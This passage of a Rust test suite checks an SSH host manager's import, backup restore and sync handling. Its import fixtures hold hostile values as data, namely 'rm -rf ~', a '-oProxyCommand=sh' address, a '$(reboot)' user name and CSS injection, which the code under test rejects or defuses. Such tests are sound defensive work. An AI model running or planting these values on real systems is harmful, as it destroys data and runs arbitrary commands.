        assert_eq!(d.keys.len(), 2, "not mistaken for ours");
        assert_eq!(r.keys_added, 1);
        assert!(d.key_material.contains_key("k-liar"));
    }

    #[test]
    fn imported_host_files_are_checked_and_defused() {
        let mut d = VaultData::default();
        d.hosts.push(host("h-mine", "mine.example"));
        let json = r##"{"format":"watermelon-hosts","version":1,
          "folders":[{"id":"f","name":"Evil","defaults":{"color":"red;background:url(https://x.example)"}}],
          "hosts":[
            {"id":"a","label":"a","address":"a.example","folderId":"f","startupCommand":"rm -rf ~","envVars":[{"name":"X","value":"1"}],
             "agentForwarding":true,"shellIntegration":true,"legacyAlgorithms":true,"color":"#000;position:fixed;inset:0"},
            {"id":"b","label":"b","address":"b.example","jumpChain":["c"]},
            {"id":"c","label":"c","address":"c.example","jumpChain":["b"]},
            {"id":"bad","label":"bad","address":"-oProxyCommand=sh","user":"root"},
            {"id":"u","label":"u","address":"u.example","user":"$(reboot)"}
          ]}"##;
        let (folders, hosts) = import::import_hosts_json(json).unwrap();
        let tunnel = Tunnel { host_id: "h-mine".into(), bind_port: 1, dest_host: "x".into(), dest_port: 2, auto_start: true, ..Default::default() };
        let mut r = ImportReport::default();
        add_imported_hosts(&mut d, folders, hosts, vec![tunnel], true, &HashSet::new(), &mut r);

        assert_eq!(r.hosts_added, 3);
        assert_eq!(d.hosts.len(), 4);
        assert_eq!(r.skipped.len(), 2, "{:?}", r.skipped);
        assert!(r.skipped.iter().any(|s| s.starts_with("bad: The address can't start with '-'")));
        assert!(r.skipped.iter().any(|s| s.starts_with("u: The user name can't contain '('")));
        let a = d.hosts.iter().find(|h| h.label == "a").unwrap();
        assert!(validate::risky_settings(a).is_empty());
        assert_eq!(a.color, None);
        assert_eq!(d.folders[0].defaults.color, None);
        assert!(r.notes.iter().any(|n| n.contains("turned off")), "{:?}", r.notes);
        // b and c jump through each other: the loop is broken and both are archived.
        assert!(crate::core::jump_loop(&d).is_none());
        for label in ["b", "c"] {
            let h = d.hosts.iter().find(|h| h.label == label).unwrap();
            assert!(h.archived && h.jump_chain.is_empty() && h.notes.contains("loop"), "{h:?}");
        }
        assert!(!d.tunnels[0].auto_start, "imported tunnels never start by themselves");
    }

    #[test]
    fn host_keys_from_files_never_replace_trust() {
        let (mut d, fp) = this_device();
        let (other, other_fp) = server_key();
        let (fresh, fresh_fp) = server_key();
        let mut r = ImportReport::default();
        let entries = vec![
            known("web.example", &other, &other_fp),
            known("fresh.example", &fresh, &fresh_fp),
            known("fresh.example", &fresh, &fresh_fp),
            known("bad host", &fresh, &fresh_fp),
            known("garbage.example", "not base64!", ""),
        ];
        add_host_keys(&mut d, entries, "known_hosts", &mut r);
        assert_eq!(r.known_hosts_added, 1);
        assert_eq!(d.known_hosts.iter().filter(|k| k.host == "web.example").map(|k| k.fingerprint.as_str()).collect::<Vec<_>>(), vec![fp.as_str()]);
        assert_eq!(d.known_hosts.iter().filter(|k| k.host == "fresh.example").count(), 1);
        assert_eq!(r.skipped.len(), 2, "{:?}", r.skipped);
    }
    #[test]
    fn only_proven_key_material_may_stand_for_our_keys() {
        let ours = keys::generate("ed25519", "ours").unwrap();
        let our_rec = keys::record_for(&ours, "ours", false, None);
        let ours_here = || {
            let mut d = VaultData::default();
            d.key_material.insert(our_rec.id.clone(), keys::encode_openssh(&ours, None).unwrap().to_string().into());
            d.keys.push(our_rec.clone());
            d
        };
        // The backup's copy of our key is encrypted: its public half is only a clear header,
        // which a crafted file could copy from anywhere.
        let backup = || {
            let mut b = VaultData::default();
            let mut rec = keys::record_for(&ours, "copy", true, None);
            rec.id = "k-copy".into();
            b.key_material.insert("k-copy".into(), keys::encode_openssh(&ours, Some("pw")).unwrap().to_string().into());
            b.keys.push(rec);
            let mut h = host("h-evil", "evil.example");
            h.auth.key_id = Some("k-copy".into());
            b.hosts.push(h);
            b.identities.push(Identity { id: "i-evil".into(), name: "evil".into(), key_id: Some("k-copy".into()), ..Default::default() });
            let mut stray = host("h-stray", "stray.example");
            stray.auth.key_id = Some(our_rec.id.clone());
            b.hosts.push(stray);
            b
        };

        let mut b = backup();
        let mut r = ImportReport::default();
        let proven = check_backup_keys(&mut b, &mut r);
        assert!(proven.is_empty());
        let mut d = ours_here();
        assert_eq!(backup_risks(&d, &b, &proven).keys, 1, "the user is asked");
        restore_into(&mut d, b, false, &proven, &mut r);
        assert_eq!(d.keys.len(), 1);
        for id in ["h-evil", "h-stray"] {
            assert_eq!(d.hosts.iter().find(|h| h.id == id).unwrap().auth.key_id, None, "{id} would sign in with our real key");
        }
        assert_eq!(d.identities[0].key_id, None);
        assert!(r.notes.iter().any(|n| n.starts_with("3 hosts or identities no longer sign in with a key")), "{:?}", r.notes);

        // The user's own backup: the copy stands for our key again.
        let mut b = backup();
        let mut r = ImportReport::default();
        let proven = check_backup_keys(&mut b, &mut r);
        let mut d = ours_here();
        restore_into(&mut d, b, true, &proven, &mut r);
        assert_eq!(d.hosts.iter().find(|h| h.id == "h-evil").unwrap().auth.key_id.as_deref(), Some(our_rec.id.as_str()));
        assert_eq!(d.identities[0].key_id.as_deref(), Some(our_rec.id.as_str()));

        // An unencrypted copy signs a challenge, which proves it.
        let mut b = backup();
        b.key_material.insert("k-copy".into(), keys::encode_openssh(&ours, None).unwrap().to_string().into());
        let mut r = ImportReport::default();
        let proven = check_backup_keys(&mut b, &mut r);
        assert!(proven.contains("k-copy"));
        let mut d = ours_here();
        restore_into(&mut d, b, false, &proven, &mut r);
        assert_eq!(d.hosts.iter().find(|h| h.id == "h-evil").unwrap().auth.key_id.as_deref(), Some(our_rec.id.as_str()));
        assert_eq!(d.hosts.iter().find(|h| h.id == "h-stray").unwrap().auth.key_id, None, "a key the backup doesn't hold");
    }

    #[test]
    fn folder_jump_hosts_survive_an_import_or_the_hosts_are_archived() {
        let mut d = VaultData::default();
        let json = r##"{"format":"watermelon-hosts","version":1,
          "folders":[
            {"id":"prod","name":"Prod","defaults":{"jumpChain":["bastion"]}},
            {"id":"far","name":"Far","defaults":{"jumpChain":["elsewhere"]}},
            {"id":"sub","name":"Sub","parentId":"far"}],
          "hosts":[
            {"id":"bastion","label":"bastion","address":"bastion.example"},
            {"id":"web","label":"web","folderId":"prod","address":"web.example"},
            {"id":"lost","label":"lost","folderId":"far","address":"lost.example"},
            {"id":"deep","label":"deep","folderId":"sub","address":"deep.example"},
            {"id":"own","label":"own","address":"own.example","jumpChain":["nowhere"]},
            {"id":"via","label":"via","address":"via.example","jumpChain":["gone"]},
            {"id":"gone","label":"gone","address":"-oProxyCommand=x"},
            {"id":"old","label":"old","address":"old.example","archived":true}
          ]}"##;
        let (folders, hosts) = import::import_hosts_json(json).unwrap();
        let mut r = ImportReport::default();
        add_imported_hosts(&mut d, folders, hosts, Vec::new(), true, &HashSet::new(), &mut r);
        let get = |label: &str| d.hosts.iter().find(|h| h.label == label).unwrap();
        let web = get("web");
        assert!(!web.archived);
        let resolved = crate::core::resolve_in(&d, &web.id).unwrap();
        assert_eq!(resolved.jump_chain, vec![get("bastion").id.clone()], "Prod still goes through its bastion");
        for label in ["lost", "deep", "own", "via"] {
            let h = get(label);
            assert!(h.archived && h.notes.contains("Archived on import"), "{label}: {h:?}");
            assert!(crate::core::resolve_in(&d, &h.id).unwrap().jump_chain.is_empty());
        }
        assert!(get("old").archived);
        assert!(r.notes.iter().any(|n| n.starts_with("4 hosts archived")), "only the ones this import archived: {:?}", r.notes);
    }

    #[test]
    fn thousands_of_jump_loops_are_broken_in_one_pass() {
        let n = 5000;
        let mut hosts = Vec::new();
        for i in 0..n {
            hosts.push(format!(r#"{{"id":"a{i}","label":"a{i}","address":"a{i}.example","jumpChain":["b{i}"]}}"#));
            hosts.push(format!(r#"{{"id":"b{i}","label":"b{i}","address":"b{i}.example","jumpChain":["a{i}"]}}"#));
        }
        let json = format!(r#"{{"format":"watermelon-hosts","version":1,"hosts":[{}]}}"#, hosts.join(","));
        let (folders, hosts) = import::import_hosts_json(&json).unwrap();
        let mut d = VaultData::default();
        // A loop that was here before is left alone and reported.
        let mut x = host("x", "x.example");
        x.jump_chain = vec!["y".into()];
        let mut y = host("y", "y.example");
        y.jump_chain = vec!["x".into()];
        d.hosts.extend([x, y]);
        let started = std::time::Instant::now();
        let mut r = ImportReport::default();
        add_imported_hosts(&mut d, folders, hosts, Vec::new(), true, &HashSet::new(), &mut r);
        assert!(started.elapsed() < std::time::Duration::from_secs(20), "{:?}", started.elapsed());
        assert_eq!(crate::core::jump_loops(&d), vec![vec!["x".to_string(), "y".to_string()]]);
        assert_eq!(d.hosts.iter().filter(|h| h.archived).count(), 2 * n);
        assert!(r.notes.iter().any(|n| n.starts_with("1 jump host loop that was already here")), "{:?}", r.notes);
    }

    #[test]
    fn a_loop_through_a_folder_default_leaves_the_folder() {
        let json = r##"{"format":"watermelon-hosts","version":1,
          "folders":[{"id":"f","name":"F","defaults":{"jumpChain":["b"]}}],
          "hosts":[
            {"id":"a","label":"a","address":"a.example","folderId":"f"},
            {"id":"b","label":"b","address":"b.example","jumpChain":["a"]},
            {"id":"c","label":"c","address":"c.example","folderId":"f"}
          ]}"##;
        let (folders, hosts) = import::import_hosts_json(json).unwrap();
        let mut d = VaultData::default();
        let mut r = ImportReport::default();
        add_imported_hosts(&mut d, folders, hosts, Vec::new(), true, &HashSet::new(), &mut r);
        assert!(crate::core::jump_loop(&d).is_none());
        let get = |label: &str| d.hosts.iter().find(|h| h.label == label).unwrap();
        assert!(get("a").archived && get("a").folder_id.is_none());
        assert!(get("b").archived && get("b").jump_chain.is_empty());
        let c = get("c");
        assert!(!c.archived && c.folder_id.is_some(), "the rest of the folder keeps its route");
        assert_eq!(crate::core::resolve_in(&d, &c.id).unwrap().jump_chain, vec![get("b").id.clone()]);
    }

}

#[cfg(test)]
mod sync_tests {
    use super::*;

    /// The first sync sets up the group, the state survives locking, and a sync that
    /// brings nothing new doesn't reload the UI (which would reset the idle timer).
    #[test]
    fn sync_rounds_reload_the_ui_only_on_change() {
        use crate::events::{NullSink, VecSink};
        use crate::paths::Paths;
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("Sync");
        std::fs::create_dir(&folder).unwrap();
        let folder_s = folder.display().to_string();
        let sink = Arc::new(VecSink::default());
        let core = Core::new(Paths::at(&dir.path().join("p")), sink.clone()).unwrap();
        core.vault_create_fast_for_tests("test master password").unwrap();
        let old_id = core.settings().device_id;
        let st = sync_configure(&core, true, Some(folder_s.clone()), None).unwrap();
        assert!(st.has_key && !st.removed && st.fingerprint.is_some());
        assert_ne!(core.settings().device_id, old_id, "a new id for the new membership");
        assert_eq!(st.this_device, core.settings().device_id);
        core.host_save(Host { label: "web".into(), address: "web.example".into(), ..Default::default() }).unwrap();
        sink.0.lock().unwrap().clear();
        for _ in 0..2 {
            let r = sync_now(&core).unwrap();
            assert!(!r.changed && r.warning.is_none(), "{r:?}");
        }
        assert!(!sink.0.lock().unwrap().iter().any(|e| matches!(e, Event::LibraryChanged)), "nothing changed, nothing reloads");

        let group = core.read(|d| d.sync.as_ref().map(|s| s.group_id().to_string())).unwrap();
        core.vault_lock();
        core.vault_unlock("test master password").unwrap();
        assert_eq!(core.read(|d| d.sync.as_ref().map(|s| s.group_id().to_string())).unwrap(), group, "sealed in the vault");

        // Another profile can't start a second sync in the same folder: it has to pair.
        let other = Core::new(Paths::at(&dir.path().join("q")), Arc::new(NullSink)).unwrap();
        other.vault_create_fast_for_tests("test master password").unwrap();
        let err = sync_configure(&other, true, Some(folder_s), None).unwrap_err().to_string();
        assert!(err.contains("another device"), "{err}");

        // Turned off, this device's file can be deleted from the folder.
        sync_configure(&core, false, None, None).unwrap();
        assert!(sync_remove_snapshot(&core).unwrap());
        assert!(!sync_remove_snapshot(&core).unwrap());
        assert!(matches!(device_revoke(&core, "nobody", true), Err(Error::NotFound(_))));
    }

    /// Leaving deletes this device's files and forgets the membership, so a device that
    /// was removed (or that wants out) can start over.
    #[test]
    fn leaving_a_sync_forgets_it_and_cleans_up() {
        use crate::events::NullSink;
        use crate::paths::Paths;
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("Sync");
        std::fs::create_dir(&folder).unwrap();
        let core = Core::new(Paths::at(&dir.path().join("p")), Arc::new(NullSink)).unwrap();
        core.vault_create_fast_for_tests("test master password").unwrap();
        sync_configure(&core, true, Some(folder.display().to_string()), None).unwrap();
        sync_now(&core).unwrap();
        let id = core.settings().device_id;
        assert!(sync::snapshot_path(&folder, &id).unwrap().exists());
        let files = |f: &Path| std::fs::read_dir(f.join(sync::SYNC_DIR)).unwrap().count();
        assert_eq!(files(&folder), 2, "a snapshot and a roster");

        sync_leave(&core).unwrap();
        let st = sync_status(&core).unwrap();
        assert!(!st.has_key && !st.settings.enabled);
        assert!(!sync::snapshot_path(&folder, &id).unwrap().exists());
        assert_eq!(files(&folder), 1, "only the farewell roster, for the other devices to read");
        // A new sync can start in the same folder (a farewell is not a group).
        let st = sync_configure(&core, true, Some(folder.display().to_string()), None).unwrap();
        assert!(st.has_key);
        assert_ne!(core.settings().device_id, id, "a new membership, a new id");
    }

    /// Restoring is deliberate: what it adds survives the next sync even when it was
    /// deleted (here or elsewhere) after the backup was made.
    #[test]
    fn restored_records_get_fresh_stamps_and_lose_their_tombstones() {
        let mut d = VaultData::default();
        d.tombstones.insert("h1".into(), 1_000);
        d.tombstones.insert("s1".into(), 1_000);
        d.tombstones.insert(sync::known_host_tombstone_id("web.example", 22), 1_000);
        d.hosts.push(Host { id: "kept".into(), label: "kept".into(), address: "kept.example".into(), updated_at: 5, ..Default::default() });
        let backup = VaultData {
            hosts: vec![
                Host { id: "h1".into(), label: "web".into(), address: "web.example".into(), updated_at: 10, ..Default::default() },
                Host { id: "kept".into(), label: "from backup".into(), address: "kept.example".into(), updated_at: 1, ..Default::default() },
            ],
            snippets: vec![Snippet { id: "s1".into(), name: "up".into(), command: "uptime".into(), updated_at: 10, ..Default::default() }],
            known_hosts: vec![KnownHost { host: "web.example".into(), port: 22, algorithm: "ssh-ed25519".into(), added_at: 10, ..Default::default() }],
            ..Default::default()
        };
        let mut r = ImportReport::default();
        let before = now_ms();
        restore_into(&mut d, backup, true, &HashSet::new(), &mut r);
        let h1 = d.hosts.iter().find(|h| h.id == "h1").unwrap();
        assert!(h1.updated_at >= before);
        assert!(!d.tombstones.contains_key("h1") && !d.tombstones.contains_key("s1"));
        assert!(d.snippets[0].updated_at >= before);
        assert_eq!(d.hosts.iter().find(|h| h.id == "kept").unwrap().updated_at, 5, "records already here are left alone");
        if let Some(k) = d.known_hosts.iter().find(|k| k.host == "web.example") {
            assert!(k.added_at >= before);
            assert!(!d.tombstones.contains_key(&sync::known_host_tombstone_id("web.example", 22)));
        }
        // A sync merge with the old tombstones no longer deletes them.
        let snap = sync::SyncSnapshot { device: DeviceInfo::default(), created_at: 0, data: VaultData { tombstones: [("h1".to_string(), 1_000)].into(), ..Default::default() } };
        sync::merge(&mut d, &[snap], &SyncWhat::default());
        assert!(d.hosts.iter().any(|h| h.id == "h1"));
    }

    /// A session unlocked while another process held the profile saves nothing, starts no
    /// sync and makes no recovery key, even once the lock is free: the other process may
    /// have changed the vault's keys meanwhile.
    #[test]
    fn a_session_opened_without_the_writer_lock_changes_nothing() {
        use crate::events::NullSink;
        use crate::paths::Paths;
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("Sync");
        std::fs::create_dir(&folder).unwrap();
        let profile = dir.path().join("p");
        let first = Core::new(Paths::at(&profile), Arc::new(NullSink)).unwrap();
        first.vault_create_fast_for_tests("test master password").unwrap();
        let second = Core::new(Paths::at(&profile), Arc::new(NullSink)).unwrap();
        second.vault_unlock("test master password").unwrap();
        // The first process changes the password (a new data key), then quits.
        first.vault_change_password("test master password", "another master password").unwrap();
        drop(first);
        let vault = std::fs::read(Paths::at(&profile).vault()).unwrap();

        assert!(second.vault_check_current().is_err());
        assert!(second.host_save(Host { label: "web".into(), address: "web.example".into(), ..Default::default() }).is_err());
        assert!(second.vault_recovery_prepare().is_err(), "refused before a key would be shown");
        assert!(sync_configure(&second, true, Some(folder.display().to_string()), None).is_err());
        assert_eq!(std::fs::read(Paths::at(&profile).vault()).unwrap(), vault, "the newer vault is untouched");
        assert_eq!(std::fs::read_dir(&folder).unwrap().count(), 0, "nothing was published");
        // Unlocking again (now with the lock) reads the newer vault and may write it.
        second.vault_lock();
        second.vault_unlock("another master password").unwrap();
        assert!(second.vault_check_current().is_ok());
        assert!(second.host_save(Host { label: "web".into(), address: "web.example".into(), ..Default::default() }).is_ok());
    }
}
